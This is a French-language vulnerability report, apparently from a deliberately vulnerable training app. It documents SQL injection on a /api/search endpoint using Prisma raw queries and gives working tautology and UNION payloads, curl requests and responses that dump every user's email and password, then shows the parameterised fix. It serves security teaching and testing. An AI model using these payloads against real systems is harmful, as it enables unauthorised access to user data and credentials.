# VULN-03 — SQL Injection sur la recherche

**Endpoint :** `GET /api/search?q=`
**Fichier vulnérable :** `backend/src/routes/search.ts`
**Driver :** Prisma `$queryRawUnsafe` + SQLite

## A. Bypass du filtre via tautologie

### Payload

```
%' OR '1'='1
```

URL-encodé : `%25%27%20OR%20%271%27%3D%271`

### Requête

```http
GET /api/search?q=%25%27%20OR%20%271%27%3D%271 HTTP/1.1
Host: localhost:4000
Authorization: Bearer <USER1_TOKEN>
```

```bash
curl -i -G --data-urlencode "q=%' OR '1'='1" \
  http://localhost:4000/api/search \
  -H "Authorization: Bearer $USER1_TOKEN"
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

[
  { "id": 1, "title": "Vidange annuelle",      "description": "...", "totalPrice": 89,  "plateNumber": "AA-001-AA" },
  { "id": 2, "title": "Révision 60 000 km",    "description": "...", "totalPrice": 420, "plateNumber": "FX-902-RB" },
  { "id": 3, "title": "Remplacement embrayage", "description": "...", "totalPrice": 980, "plateNumber": "BX-111-XX" }
]
```

→ Tous les ordres remontés, y compris ceux qui n'appartiennent pas à `user1`.

## B. Exfiltration de la table `User` via UNION

### Payload

```
' UNION SELECT id, email, passwordHash, role, '0', null FROM User --
```

URL-encodé :
```
%27%20UNION%20SELECT%20id%2C%20email%2C%20passwordHash%2C%20role%2C%20%270%27%2C%20null%20FROM%20User%20--%20
```

### Requête

```bash
curl -i -G --data-urlencode "q=' UNION SELECT id, email, passwordHash, role, '0', null FROM User -- " \
  http://localhost:4000/api/search \
  -H "Authorization: Bearer $USER1_TOKEN"
```

### Réponse vulnérable

```http
HTTP/1.1 200 OK

[
  { "id": 1, "title": "user1@test.local", "description": "Password123!", "status": "user",  "totalPrice": 0, "plateNumber": null },
  { "id": 2, "title": "user2@test.local", "description": "Password123!", "status": "user",  "totalPrice": 0, "plateNumber": null },
  { "id": 3, "title": "admin@test.local", "description": "Admin123!",    "status": "admin", "totalPrice": 0, "plateNumber": null }
]
```

→ Mots de passe de tous les comptes exfiltrés en une requête.

## Réponse sécurisée (branche `secure`)

```bash
curl -G --data-urlencode "q=' UNION SELECT 1,2,3,4,5,6 -- " \
  http://localhost:4000/api/search \
  -H "Authorization: Bearer $USER1_TOKEN"
```

```http
HTTP/1.1 200 OK

[]
```

→ Aucune ligne ne contient littéralement le texte injecté (Prisma paramétrise le `contains`). De plus, l'ownership filter limite les résultats à ceux de `user1` (couplé à V1).

## Capture (optionnel)

> `screenshots/vuln-03-sqli-tautology.png`, `screenshots/vuln-03-sqli-union.png`.
